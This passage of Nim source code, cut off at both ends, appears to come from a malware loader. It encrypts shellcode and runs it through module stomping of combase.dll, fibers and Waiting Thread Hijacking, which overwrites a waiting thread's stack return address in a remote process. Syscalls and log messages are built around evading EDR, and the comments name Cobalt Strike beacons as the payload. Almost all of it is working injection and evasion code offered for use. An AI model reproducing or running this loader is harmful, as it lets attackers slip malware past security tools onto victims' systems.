      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let status1 = NtAllocateVirtualMemory(
          cast[HANDLE](-1),
          addr payloadAddr,
          0,
          addr payloadSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE
        )
        if status1 != 0:
          when defined(VERBOSE):
            echo &"[!] NtAllocateVirtualMemory failed: {status1:#x}"
          return false
      else:
        payloadAddr = VirtualAlloc(nil, payloadSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
        if payloadAddr == nil:
          when defined(VERBOSE):
            echo "[!] VirtualAlloc failed"
          return false

      when defined(VERBOSE):
        echo &"[+] Allocated {payloadSize} bytes for encrypted shellcode at {cast[int](payloadAddr):#x}"

      # Step 5: Write encrypted shellcode
      copyMem(payloadAddr, unsafeAddr encryptedShellcode[0], encryptedShellcode.len)

      # Step 6: Prepare Module Stomping (map DLL, get entry point)
      when defined(VERBOSE):
        echo &"[*] Mapping {dllPath} into current process..."

      let (success, info) = moduleStompPrepare(dllPath, stubData.len)
      if not success:
        return false

      when defined(VERBOSE):
        echo &"[+] Mapped {dllPath} successfully"
        echo &"[+] Entry point at: {cast[int](info.entryPoint):#x}"

      # Step 7: Patch Caro-Kann stub with shellcode address, size, and XOR key
      patchCaroKannStub(stubData, payloadAddr, encryptedShellcode.len, xorKey)

      # Step 8: Change entry point protection to RW
      var oldProtect: DWORD
      if VirtualProtect(info.entryPoint, SIZE_T(stubData.len), PAGE_READWRITE, addr oldProtect) == 0:
        when defined(VERBOSE):
          echo &"[!] VirtualProtect (RW) failed. Error: {GetLastError()}"
        return false

      # Step 9: Write Caro-Kann stub to entry point
      copyMem(info.entryPoint, unsafeAddr stubData[0], stubData.len)

      when defined(VERBOSE):
        echo &"[+] Wrote {stubData.len} bytes of Caro-Kann stub to {dllPath} entry point"

      # Step 10: Restore memory protection
      var dummy: DWORD
      if VirtualProtect(info.entryPoint, SIZE_T(stubData.len), oldProtect, addr dummy) == 0:
        when defined(VERBOSE):
          echo &"[!] VirtualProtect (restore) failed. Error: {GetLastError()}"
        return false

      when defined(VERBOSE):
        echo "[+] Entry point stomped with Caro-Kann stub (memory attribution to combase.dll)"

      # Step 11: Create fiber pointing to stomped entry point (Caro-Kann stub)
      when defined(VERBOSE):
        echo "[*] Creating fiber with Caro-Kann stub as start address..."

      let caroFiber = CreateFiber(0, cast[LPFIBER_START_ROUTINE](info.entryPoint), nil)
      if caroFiber == nil:
        when defined(VERBOSE):
          echo "[-] Failed to create fiber"
        return false

      when defined(VERBOSE):
        echo "[+] Fiber created successfully (points to Caro-Kann stub in combase.dll)"

      # Step 12: Switch to fiber (Caro-Kann decryptor executes from combase.dll!)
      when defined(VERBOSE):
        echo &"[*] Switching to fiber (USER-MODE ONLY - EDR CANNOT SEE THIS!)..."
        echo &"[*] Caro-Kann stub will sleep {CARO_SLEEP_MS}ms in combase.dll memory"
        echo "[*] Memory layout: RW encrypted shellcode + RX clean stub in combase.dll"

      SwitchToFiber(caroFiber)

      # Note: Caro-Kann stub will:
      # 1. Sleep for CARO_SLEEP_MS (default 10s) - from combase.dll!
      # 2. XOR decrypt shellcode in place
      # 3. Change memory protection to RX
      # 4. Jump to decrypted shellcode

      when defined(VERBOSE):
        echo "[+] Returned from fiber execution"

      # Cleanup
      DeleteFiber(caroFiber)
      VirtualFree(payloadAddr, 0, MEM_RELEASE)

      when defined(VERBOSE):
        echo "[+] Fibers + Module Stomping + Caro-Kann complete (ULTIMATE STEALTH!)"

      return true

  when USE_FIBERS and USE_MODULE_STOMPING and USE_CARO_INLINE:
    proc fibersModuleStompCaroKannXor2(shellcode: seq[byte], dllPath: string, xorKey: uint32): bool =
      when defined(VERBOSE):
        echo "[*] Fibers + Module Stomping + Caro-Kann XOR2 mode (ULTIMATE STEALTH!)"
        echo &"[*] DLL: {dllPath}"
        echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"
        echo "[*] EDR kernel drivers CANNOT see fiber switches (user-mode only!)"

      let mainFiber = ConvertThreadToFiber(nil)
      if mainFiber == nil:
        return false

      var encryptedShellcode = xorEncrypt32(shellcode, xorKey)
      var payloadAddr: PVOID = nil
      var payloadSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let status1 = NtAllocateVirtualMemory(cast[HANDLE](-1), addr payloadAddr, 0, addr payloadSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
        if status1 != 0: return false
      else:
        payloadAddr = VirtualAlloc(nil, payloadSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
        if payloadAddr == nil: return false

      copyMem(payloadAddr, unsafeAddr encryptedShellcode[0], encryptedShellcode.len)

      let sleepAddr = cast[pointer](Sleep)
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let ntProtectAddr = cast[pointer](NtProtectVirtualMemory)
      else:
        let ntProtectAddr = cast[pointer](VirtualProtect)

      let stubData = generateCaroKannStub(payloadAddr, encryptedShellcode.len, xorKey, CARO_SLEEP_MS, sleepAddr, ntProtectAddr)
      let (success, info) = moduleStompPrepare(dllPath, stubData.len)
      if not success:
        VirtualFree(payloadAddr, 0, MEM_RELEASE)
        return false

      var oldProtect: DWORD
      if VirtualProtect(info.entryPoint, SIZE_T(stubData.len), PAGE_READWRITE, addr oldProtect) == 0:
        VirtualFree(payloadAddr, 0, MEM_RELEASE)
        return false

      copyMem(info.entryPoint, unsafeAddr stubData[0], stubData.len)

      var dummy: DWORD
      discard VirtualProtect(info.entryPoint, SIZE_T(stubData.len), oldProtect, addr dummy)

      let caroFiber = CreateFiber(0, cast[LPFIBER_START_ROUTINE](info.entryPoint), nil)
      if caroFiber == nil:
        VirtualFree(payloadAddr, 0, MEM_RELEASE)
        return false

      SwitchToFiber(caroFiber)
      DeleteFiber(caroFiber)
      VirtualFree(payloadAddr, 0, MEM_RELEASE)
      return true

  # Plain Fibers + Caro-Kann XOR2: Basic fiber execution with inline XOR2 stub
  when USE_FIBERS and USE_CARO_INLINE and not USE_MODULE_STOMPING:
    proc fibersCaroKannXor2(shellcode: seq[byte], xorKey: uint32): bool =
      ## Fibers + Caro-Kann XOR2: User-mode threading with inline encrypted stub
      when defined(VERBOSE):
        echo "[*] Fibers + Caro-Kann XOR2 mode"
        echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"
        echo "[*] EDR kernel drivers CANNOT see fiber switches (user-mode only!)"

      # Convert current thread to fiber first
      let mainFiber = ConvertThreadToFiber(nil)
      if mainFiber == nil:
        when defined(VERBOSE):
          echo "[-] Failed to convert thread to fiber"
        return false

      when defined(VERBOSE):
        echo "[+] Thread converted to fiber successfully"

      # Setup Caro-Kann XOR2 (encrypt + generate stub)
      let (stubAddr, stubSize) = setupCaroKannXor2(shellcode, xorKey, CARO_SLEEP_MS)
      if stubAddr == nil:
        when defined(VERBOSE):
          echo "[-] Caro-Kann XOR2 setup failed"
        return false

      when defined(VERBOSE):
        echo &"[+] Caro-Kann stub ready at 0x{cast[ByteAddress](stubAddr):X} ({stubSize} bytes)"

      # Create fiber pointing to the decryptor stub
      let caroFiber = CreateFiber(0, cast[LPFIBER_START_ROUTINE](stubAddr), nil)
      if caroFiber == nil:
        when defined(VERBOSE):
          echo "[-] Failed to create fiber"
        return false

      when defined(VERBOSE):
        echo "[+] Fiber created successfully (points to Caro-Kann XOR2 stub)"
        echo &"[*] Switching to fiber (USER-MODE ONLY - EDR CANNOT SEE THIS!)..."
        echo &"[*] Stub will sleep {CARO_SLEEP_MS}ms, decrypt, then execute"

      # Switch to fiber (executes decryptor stub)
      SwitchToFiber(caroFiber)

      when defined(VERBOSE):
        echo "[+] Returned from fiber execution"

      # Cleanup
      DeleteFiber(caroFiber)

      when defined(VERBOSE):
        echo "[+] Fibers + Caro-Kann XOR2 complete"

      return true



#═══════════════════════════════════════════════════════════════
# CARO-KANN: Memory Scan Evasion
#═══════════════════════════════════════════════════════════════
# WAITING THREAD HIJACKING - REGISTER-PRESERVING STUB BUILDER
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_THREAD_HIJACK:
    # Context initialization trampoline for clean thread context
    # MINIMAL version - only stack alignment, NO register zeroing
    proc buildContextInitStub(beaconAddr: PVOID): seq[byte] =
      ## Minimal context stub: stack alignment + shadow space only
      ## NO register zeroing (some beacons may need existing register values)
      var stub = newSeq[byte](60)  # Increased from 40 to fit all instructions
      var i = 0
      # Save non-volatile registers
      stub[i] = 0x53; i.inc; stub[i] = 0x55; i.inc; stub[i] = 0x56; i.inc; stub[i] = 0x57; i.inc
      stub[i] = 0x41; stub[i+1] = 0x54; i.inc(2); stub[i] = 0x41; stub[i+1] = 0x55; i.inc(2)
      stub[i] = 0x41; stub[i+1] = 0x56; i.inc(2); stub[i] = 0x41; stub[i+1] = 0x57; i.inc(2)
      # Align stack and allocate shadow space (THIS is what fixes movaps crashes)
      stub[i] = 0x48; stub[i+1] = 0x89; stub[i+2] = 0xE5; i.inc(3)  # mov rbp, rsp
      stub[i] = 0x48; stub[i+1] = 0x83; stub[i+2] = 0xE4; stub[i+3] = 0xF0; i.inc(4)  # and rsp, -0x10
      stub[i] = 0x48; stub[i+1] = 0x83; stub[i+2] = 0xEC; stub[i+3] = 0x28; i.inc(4)  # sub rsp, 0x28
      # Call beacon WITHOUT zeroing registers
      stub[i] = 0x48; stub[i+1] = 0xB8; i.inc(2); copyMem(addr stub[i], unsafeAddr beaconAddr, 8); i.inc(8)
      stub[i] = 0xFF; stub[i+1] = 0xD0; i.inc(2)  # call rax
      # Restore context
      stub[i] = 0x48; stub[i+1] = 0x89; stub[i+2] = 0xEC; i.inc(3); stub[i] = 0x41; stub[i+1] = 0x5F; i.inc(2)
      stub[i] = 0x41; stub[i+1] = 0x5E; i.inc(2); stub[i] = 0x41; stub[i+1] = 0x5D; i.inc(2)
      stub[i] = 0x41; stub[i+1] = 0x5C; i.inc(2); stub[i] = 0x5F; i.inc; stub[i] = 0x5E; i.inc
      stub[i] = 0x5D; i.inc; stub[i] = 0x5B; i.inc; stub[i] = 0xC3; i.inc
      stub.setLen(i); return stub

    # Build a register-preserving stub that wraps the shellcode
    # Structure: [8 bytes saved return][stub code][shellcode]
    # Based on the C++ reference implementation from waiting_thread_hijacking
    proc buildWTHStub(shellcode: seq[byte]): seq[byte] =
      # C++ reference stub (69 bytes total):
      # [8 bytes return] [pushfq] [push 15 regs] [call shellcode] [pop 15 regs] [popfq] [jmp [rip-69]]
      const STUB_SIZE = 69

      var fullPayload = newSeq[byte](STUB_SIZE + shellcode.len)

      # Exact copy of C++ reference stub from waiting_thread_hijacking/shellcode.h
      const stub: array[69, byte] = [
        0x90'u8, 0x90'u8, 0x90'u8, 0x90'u8, 0x90'u8, 0x90'u8, 0x90'u8, 0x90'u8,  # Offset 0-7: placeholder for return address
        0x66'u8, 0x9C'u8, 0x50'u8, 0x51'u8,  # Offset 8-11: pushfq, push rax, push rcx, push rdx
        0x52'u8, 0x53'u8, 0x55'u8, 0x56'u8, 0x57'u8, 0x41'u8, 0x50'u8, 0x41'u8, 0x51'u8, 0x41'u8, 0x52'u8, 0x41'u8,  # Offset 12-27
        0x53'u8, 0x41'u8, 0x54'u8, 0x41'u8, 0x55'u8, 0x41'u8, 0x56'u8, 0x41'u8, 0x57'u8, 0xE8'u8, 0x1F'u8, 0x00'u8,  # Offset 28-39
        0x00'u8, 0x00'u8, 0x41'u8, 0x5F'u8, 0x41'u8, 0x5E'u8, 0x41'u8, 0x5D'u8, 0x41'u8, 0x5C'u8, 0x41'u8, 0x5B'u8,  # Offset 40-51
        0x41'u8, 0x5A'u8, 0x41'u8, 0x59'u8, 0x41'u8, 0x58'u8, 0x5F'u8, 0x5E'u8, 0x5D'u8, 0x5B'u8, 0x5A'u8, 0x59'u8,  # Offset 52-63
        0x58'u8, 0x66'u8, 0x9D'u8, 0xFF'u8, 0x25'u8, 0xBB'u8, 0xFF'u8, 0xFF'u8, 0xFF'u8  # Offset 64-68: pop rax, popfq, jmp [rip-69]
      ]

      # Copy stub to payload
      for i in 0..<STUB_SIZE:
        fullPayload[i] = stub[i]

      # Append shellcode after stub
      for i in 0..<shellcode.len:
        fullPayload[STUB_SIZE + i] = shellcode[i]

      return fullPayload

    # Build WTH stub with context initialization for clean thread state
    # Structure: [8 bytes return][WTH stub][Context init stub][shellcode]
    # This fixes crashes with Cobalt Strike beacons that expect clean thread context
    proc buildWTHStubWithContext(shellcode: seq[byte], remoteBaseAddr: PVOID): seq[byte] =
      const WTH_STUB_SIZE = 69
      const CONTEXT_STUB_SIZE = 51  # Minimal stub - stack align only, no register zeroing
      const TOTAL_HEADER_SIZE = WTH_STUB_SIZE + CONTEXT_STUB_SIZE

      var fullPayload = newSeq[byte](TOTAL_HEADER_SIZE + shellcode.len)

      # Step 1: Copy WTH stub - CALL context stub at offset 69
      # CALL at offset 33, after CALL RIP=38, context at 69, so offset = 69-38 = 31 (0x1F)
      # Flow: WTH stub → context stub → beacon
      const stub: array[69, byte] = [
        0x90'u8, 0x90'u8, 0x90'u8, 0x90'u8, 0x90'u8, 0x90'u8, 0x90'u8, 0x90'u8,  # Offset 0-7: placeholder for return address
        0x66'u8, 0x9C'u8, 0x50'u8, 0x51'u8,  # Offset 8-11: pushfq, push rax, push rcx, push rdx
        0x52'u8, 0x53'u8, 0x55'u8, 0x56'u8, 0x57'u8, 0x41'u8, 0x50'u8, 0x41'u8, 0x51'u8, 0x41'u8, 0x52'u8, 0x41'u8,  # Offset 12-27
        0x53'u8, 0x41'u8, 0x54'u8, 0x41'u8, 0x55'u8, 0x41'u8, 0x56'u8, 0x41'u8, 0x57'u8, 0xE8'u8, 0x1F'u8, 0x00'u8,  # Offset 28-39 (CALL context stub at +31)
        0x00'u8, 0x00'u8, 0x41'u8, 0x5F'u8, 0x41'u8, 0x5E'u8, 0x41'u8, 0x5D'u8, 0x41'u8, 0x5C'u8, 0x41'u8, 0x5B'u8,  # Offset 40-51
        0x41'u8, 0x5A'u8, 0x41'u8, 0x59'u8, 0x41'u8, 0x58'u8, 0x5F'u8, 0x5E'u8, 0x5D'u8, 0x5B'u8, 0x5A'u8, 0x59'u8,  # Offset 52-63
        0x58'u8, 0x66'u8, 0x9D'u8, 0xFF'u8, 0x25'u8, 0xBB'u8, 0xFF'u8, 0xFF'u8, 0xFF'u8  # Offset 64-68: pop rax, popfq, jmp [rip-69]
      ]

      # Copy WTH stub to payload
      for i in 0..<WTH_STUB_SIZE:
        fullPayload[i] = stub[i]

      # Step 2: Build context initialization stub
      # Beacon will be at: remoteBaseAddr + TOTAL_HEADER_SIZE
      let beaconAddr = cast[PVOID](cast[ULONGLONG](remoteBaseAddr) + TOTAL_HEADER_SIZE.ULONGLONG)
      let contextStub = buildContextInitStub(beaconAddr)

      # Copy context stub to payload
      for i in 0..<contextStub.len:
        fullPayload[WTH_STUB_SIZE + i] = contextStub[i]

      # Step 3: Copy shellcode after context stub
      for i in 0..<shellcode.len:
        fullPayload[TOTAL_HEADER_SIZE + i] = shellcode[i]

      return fullPayload

    # Validate that return address points to a system DLL
    proc checkReturnTarget(retAddr: ULONGLONG): bool =
      if retAddr == 0:
        return false

      # On x64 Windows, system DLLs are loaded in high memory (0x7FF00000000 - 0x7FFFFFFFFFFF)
      # This range contains ntdll, kernel32, kernelbase, user32, gdi32, etc.
      # We accept any address in this range as it's unlikely to be user-allocated memory
      const SYSTEM_DLL_MIN: ULONGLONG = 0x7FF000000000
      const SYSTEM_DLL_MAX: ULONGLONG = 0x7FFFFFFFFFFF

      if retAddr >= SYSTEM_DLL_MIN and retAddr <= SYSTEM_DLL_MAX:
        when defined(VERBOSE):
          echo &"[+] Return address in system DLL range: {retAddr:#x}"
        return true

      when defined(VERBOSE):
        echo &"[!] Return address outside system DLL range: {retAddr:#x}"
      return false

    # Main WTH injection logic
    # Now accepts RAW shellcode and builds context-aware wrapper internally
    proc executeWTHInjection(pid: DWORD, shellcode: seq[byte]): bool =
      when defined(VERBOSE):
        echo &"[*] Starting Waiting Thread Hijacking for PID {pid}"
        echo &"[*] Raw shellcode size: {shellcode.len} bytes"

      # STEP 1: Enumerate threads using NtQuerySystemInformation
      const SystemProcessInformation = SYSTEM_INFORMATION_CLASS(5)

      # Dynamic buffer for system information
      var bufSize: ULONG = 1024 * 1024  # Start with 1MB
      var buffer: pointer = nil
      var status: NTSTATUS = 0xC0000004'i32  # STATUS_INFO_LENGTH_MISMATCH

      while status == 0xC0000004'i32:
        if buffer != nil:
          dealloc(buffer)

        buffer = alloc(bufSize)
        if buffer == nil:
          when defined(VERBOSE):
            echo "[!] Failed to allocate buffer for thread enumeration"
          return false

        var returnLength: ULONG = 0
        status = NtQuerySystemInformation(
          SystemProcessInformation,
          buffer,
          bufSize,
          addr returnLength
        )

        if status == 0xC0000004'i32:
          bufSize = returnLength + 4096

      if status != 0:
        when defined(VERBOSE):
          echo &"[!] NtQuerySystemInformation failed: {status:#x}"
        if buffer != nil:
          dealloc(buffer)
        return false

      when defined(VERBOSE):
        echo "[+] Successfully enumerated system processes"

      # STEP 2: Find target process and its threads
      var procInfo = cast[ptr SYSTEM_PROCESS_INFORMATION](buffer)
      var found = false

      while true:
        if cast[DWORD](procInfo.UniqueProcessId) == pid:
          found = true
          break

        if procInfo.NextEntryOffset == 0:
          break

        procInfo = cast[ptr SYSTEM_PROCESS_INFORMATION](
          cast[int](procInfo) + procInfo.NextEntryOffset.int
        )

      if not found:
        when defined(VERBOSE):
          echo &"[!] Process {pid} not found in system process list"
        dealloc(buffer)
        return false

      when defined(VERBOSE):
        echo &"[+] Found target process with {procInfo.NumberOfThreads} threads"

      # STEP 3: Open process handle with required permissions
      var hProcess: HANDLE = 0
      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        # Use NtOpenProcess syscall for EDR evasion
        var oa: OBJECT_ATTRIBUTES
        oa.Length = cast[ULONG](sizeof(OBJECT_ATTRIBUTES))
        oa.RootDirectory = 0
        oa.ObjectName = nil
        oa.Attributes = 0
        oa.SecurityDescriptor = nil
        oa.SecurityQualityOfService = nil

        var cid: CLIENT_ID
        cid.UniqueProcess = cast[HANDLE](pid)
        cid.UniqueThread = 0

        let openStatus = NtOpenProcess(
          addr hProcess,
          PROCESS_VM_READ or PROCESS_VM_WRITE or PROCESS_VM_OPERATION or PROCESS_QUERY_INFORMATION,
          addr oa,
          addr cid
        )
        if openStatus != 0 or hProcess == 0:
          when defined(VERBOSE):
            echo &"[!] NtOpenProcess failed: 0x{openStatus:08X}"
          dealloc(buffer)
          return false
      else:
        # Use WinAPI when syscalls not enabled
        hProcess = OpenProcess(
          PROCESS_VM_READ or PROCESS_VM_WRITE or PROCESS_VM_OPERATION or PROCESS_QUERY_INFORMATION,
          WINBOOL(FALSE),
          pid
        )
        if hProcess == 0:
          when defined(VERBOSE):
            echo &"[!] OpenProcess failed: {GetLastError()}"
          dealloc(buffer)
          return false

      # STEP 4: Iterate through threads to find suitable WrQueue thread
      let threadCount = procInfo.NumberOfThreads
      let threadsPtr = addr procInfo.Threads[0]
      var suitableRsp: ULONGLONG = 0
      var originalReturn: ULONGLONG = 0
      var targetTid: DWORD = 0

      for i in 0..<threadCount:
        let threadInfo = cast[ptr SYSTEM_THREAD_INFORMATION](
          cast[int](threadsPtr) + i * sizeof(SYSTEM_THREAD_INFORMATION)
        )

        let tid = cast[DWORD](threadInfo.ClientId.UniqueThread)

        when defined(VERBOSE):
          echo &"[*] Thread {tid}: State={threadInfo.ThreadState}, WaitReason={threadInfo.WaitReason}"

        # Filter: Thread in Waiting state with WaitReason == WrQueue (15)
        # WrQueue threads are more stable for hijacking as they're waiting on KQUEUE objects
        if threadInfo.ThreadState == Waiting and threadInfo.WaitReason == WrQueue:
          when defined(VERBOSE):
            echo &"[*] Found WrQueue thread TID {tid}"

          # Open thread to get context
          var hThread: HANDLE = 0
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            # Use NtOpenThread syscall for stealth
            var clientId: CLIENT_ID
            clientId.UniqueProcess = 0  # Not used for NtOpenThread
            clientId.UniqueThread = cast[HANDLE](tid)

            var oa: OBJECT_ATTRIBUTES
            oa.Length = cast[ULONG](sizeof(OBJECT_ATTRIBUTES))
            oa.RootDirectory = 0
            oa.ObjectName = nil
            oa.Attributes = 0
            oa.SecurityDescriptor = nil
            oa.SecurityQualityOfService = nil

            let openStatus = NtOpenThread(addr hThread, THREAD_GET_CONTEXT or THREAD_QUERY_INFORMATION, addr oa, addr clientId)
            if openStatus != 0:
              when defined(VERBOSE):
                echo &"[!] NtOpenThread failed for TID {tid}: {openStatus:#x}"
              continue
          else:
            # Fallback to WinAPI
            hThread = OpenThread(THREAD_GET_CONTEXT or THREAD_QUERY_INFORMATION, WINBOOL(FALSE), tid)
            if hThread == 0:
              when defined(VERBOSE):
                echo &"[!] OpenThread failed for TID {tid}"
              continue

          # Get thread context to read RSP
          var ctx: CONTEXT
          ctx.ContextFlags = CONTEXT_INTEGER or CONTEXT_CONTROL

          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            let ctxStatus = NtGetContextThread(hThread, addr ctx)
            CloseHandle(hThread)

            if ctxStatus != 0:
              when defined(VERBOSE):
                echo &"[!] NtGetContextThread failed: {ctxStatus:#x}"
              continue
          else:
            # Use standard WinAPI
            if GetThreadContext(hThread, addr ctx) == 0:
              when defined(VERBOSE):
                echo &"[!] GetThreadContext failed"
              CloseHandle(hThread)
              continue
            CloseHandle(hThread)

          # Read return address from stack (RSP points to return address)
          var retAddr: ULONGLONG = 0
          var bytesRead: SIZE_T = 0

          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            # Use NtReadVirtualMemory syscall for stealth
            let readStatus = NtReadVirtualMemory(
              hProcess,
              cast[PVOID](ctx.Rsp),
              addr retAddr,
              cast[SIZE_T](sizeof(ULONGLONG)),
              addr bytesRead
            )
            if readStatus != 0 or bytesRead != sizeof(ULONGLONG):
              when defined(VERBOSE):
                echo &"[!] NtReadVirtualMemory failed at RSP {ctx.Rsp:#x}: {readStatus:#x}"
              continue
          else:
            # Fallback to WinAPI
            if ReadProcessMemory(
              hProcess,
              cast[LPVOID](ctx.Rsp),
              addr retAddr,
              sizeof(ULONGLONG),
              addr bytesRead
            ) == 0 or bytesRead != sizeof(ULONGLONG):
              when defined(VERBOSE):
                echo &"[!] Failed to read return address from RSP {ctx.Rsp:#x}"
              continue

          when defined(VERBOSE):
            echo &"[*] Thread RSP: {ctx.Rsp:#x}, Return: {retAddr:#x}"

          # Validate return address
          if not checkReturnTarget(retAddr):
            when defined(VERBOSE):
              echo "[!] Return address not in system DLL - skipping"
            continue

          # Found suitable thread!
          suitableRsp = ctx.Rsp
          originalReturn = retAddr
          targetTid = tid

          when defined(VERBOSE):
            echo "[+] Selected thread for hijacking!"
            echo &"[*]   TID: {tid}"
            echo &"[*]   RSP: {ctx.Rsp:#x}"
            echo &"[*]   Original return: {retAddr:#x}"
          break

      dealloc(buffer)

      if suitableRsp == 0:
        when defined(VERBOSE):
          echo "[!] No suitable WrQueue thread found"
        CloseHandle(hProcess)
        return false

      # STEP 5: Allocate memory for wrapped shellcode with context stub
      # Calculate total size: WTH stub (69) + Context stub (80) + Shellcode
      const CONTEXT_OVERHEAD = 69 + 80
      var shellcodeAddr: PVOID = nil
      var regionSize: SIZE_T = cast[SIZE_T](CONTEXT_OVERHEAD + shellcode.len)

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        status = NtAllocateVirtualMemory(
          hProcess,
          addr shellcodeAddr,
          0,
          addr regionSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtAllocateVirtualMemory failed: {status:#x}"
          CloseHandle(hProcess)
          return false
      else:
        shellcodeAddr = VirtualAllocEx(
          hProcess,
          nil,
          cast[SIZE_T](CONTEXT_OVERHEAD + shellcode.len),
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE
        )
        if shellcodeAddr == nil:
          when defined(VERBOSE):
            echo "[!] VirtualAllocEx failed"
          CloseHandle(hProcess)
          return false

      when defined(VERBOSE):
        echo &"[+] Allocated memory at {cast[ULONGLONG](shellcodeAddr):#x}"

      # STEP 6: Build wrapped shellcode with context initialization
      # Now that we have the remote address, we can build the context-aware payload
      let wrappedShellcode = buildWTHStubWithContext(shellcode, shellcodeAddr)

      when defined(VERBOSE):
        echo &"[+] Built context-aware payload: {wrappedShellcode.len} bytes (WTH + Context + Shellcode)"

      # STEP 7: Write wrapped shellcode to remote process
      var bytesWritten: SIZE_T = 0

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        status = NtWriteVirtualMemory(
          hProcess,
          shellcodeAddr,
          unsafeAddr wrappedShellcode[0],
          cast[SIZE_T](wrappedShellcode.len),
          addr bytesWritten
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtWriteVirtualMemory failed: {status:#x}"
          CloseHandle(hProcess)
          return false
      else:
        if WriteProcessMemory(
          hProcess,
          shellcodeAddr,
          unsafeAddr wrappedShellcode[0],
          cast[SIZE_T](wrappedShellcode.len),
          addr bytesWritten
        ) == 0:
          when defined(VERBOSE):
            echo "[!] WriteProcessMemory failed"
          CloseHandle(hProcess)
          return false

      when defined(VERBOSE):
        echo &"[+] Wrote {bytesWritten} bytes of wrapped shellcode with context init"

      # STEP 8: Write original return address at offset 0
      bytesWritten = 0

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        status = NtWriteVirtualMemory(
          hProcess,
          shellcodeAddr,
          addr originalReturn,
          sizeof(ULONGLONG),
          addr bytesWritten
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] Failed to write original return: {status:#x}"
          CloseHandle(hProcess)
          return false
      else:
        if WriteProcessMemory(
          hProcess,
          shellcodeAddr,
          addr originalReturn,
          sizeof(ULONGLONG),
          addr bytesWritten
        ) == 0:
          when defined(VERBOSE):
            echo "[!] Failed to write original return"
          CloseHandle(hProcess)
          return false

      when defined(VERBOSE):
        echo &"[+] Wrote original return address ({originalReturn:#x}) to shellcode"

      # STEP 9: Change memory protection to RX
      var oldProtect: ULONG = 0
      var protectAddr: PVOID = shellcodeAddr
      var protectSize: SIZE_T = cast[SIZE_T](wrappedShellcode.len)

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        status = NtProtectVirtualMemory(
          hProcess,
          addr protectAddr,
          addr protectSize,
          PAGE_EXECUTE_READ,
          addr oldProtect
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtProtectVirtualMemory failed: {status:#x}"
          CloseHandle(hProcess)
          return false
      else:
        if VirtualProtectEx(
          hProcess,
          shellcodeAddr,
          cast[SIZE_T](wrappedShellcode.len),
          PAGE_EXECUTE_READ,
          addr oldProtect
        ) == 0:
          when defined(VERBOSE):
            echo "[!] VirtualProtectEx failed"
          CloseHandle(hProcess)
          return false

      when defined(VERBOSE):
        echo "[+] Changed memory protection to RX"

      # STEP 10: Overwrite return address on stack to point to shellcode+8
      let shellcodeEntry = cast[ULONGLONG](shellcodeAddr) + 8  # Skip the 8-byte saved return
      bytesWritten = 0

      when defined(VERBOSE):
        echo &"[*] Hijacking stack: overwriting {suitableRsp:#x} with {shellcodeEntry:#x}"

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        status = NtWriteVirtualMemory(
          hProcess,
          cast[PVOID](suitableRsp),
          addr shellcodeEntry,
          sizeof(ULONGLONG),
          addr bytesWritten
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] Failed to overwrite return address: {status:#x}"
          CloseHandle(hProcess)
          return false
      else:
        if WriteProcessMemory(
          hProcess,
          cast[LPVOID](suitableRsp),
          addr shellcodeEntry,
          sizeof(ULONGLONG),
          addr bytesWritten
        ) == 0:
          when defined(VERBOSE):
            echo "[!] Failed to overwrite return address"
          CloseHandle(hProcess)
          return false

      CloseHandle(hProcess)

      when defined(VERBOSE):
        echo "[+] Successfully hijacked thread stack!"
        echo &"[+] Thread {targetTid} will execute shellcode when it wakes up"

      return true

#═══════════════════════════════════════════════════════════════
# CARO-KANN XOR2: WTH + Inline Decryptor Stub
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_THREAD_HIJACK and USE_CARO_INLINE:
    proc executeWTHInjectionCaroKannXor2(pid: DWORD, shellcode: seq[byte], xorKey: uint32, sleepMs: DWORD): bool =
      when defined(VERBOSE):
        echo &"[*] Starting WTH + Caro-Kann XOR2 for PID {pid}"
        echo &"[*] Shellcode size: {shellcode.len} bytes"
        echo &"[*] XOR key: {xorKey:#x}, Sleep: {sleepMs}ms"

      # STEP 1: Encrypt shellcode
      let encryptedShellcode = xorEncrypt32(shellcode, xorKey)

      # STEP 2: Get function addresses (addresses valid in remote process too)
      when defined(iatHashing):
        let sleepAddr = cast[pointer](getSleep())
        # NtProtectVirtualMemory - use direct call for now (indirect syscalls handle this differently)
        let ntProtectAddr = cast[pointer](GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtProtectVirtualMemory"))
      else:
        let sleepAddr = cast[pointer](GetProcAddress(GetModuleHandleA("kernel32.dll"), "Sleep"))
        let ntProtectAddr = cast[pointer](GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtProtectVirtualMemory"))

      if sleepAddr == nil or ntProtectAddr == nil:
        when defined(VERBOSE):
          echo "[!] Failed to resolve required functions"
        return false

      # STEP 3: Open process handle
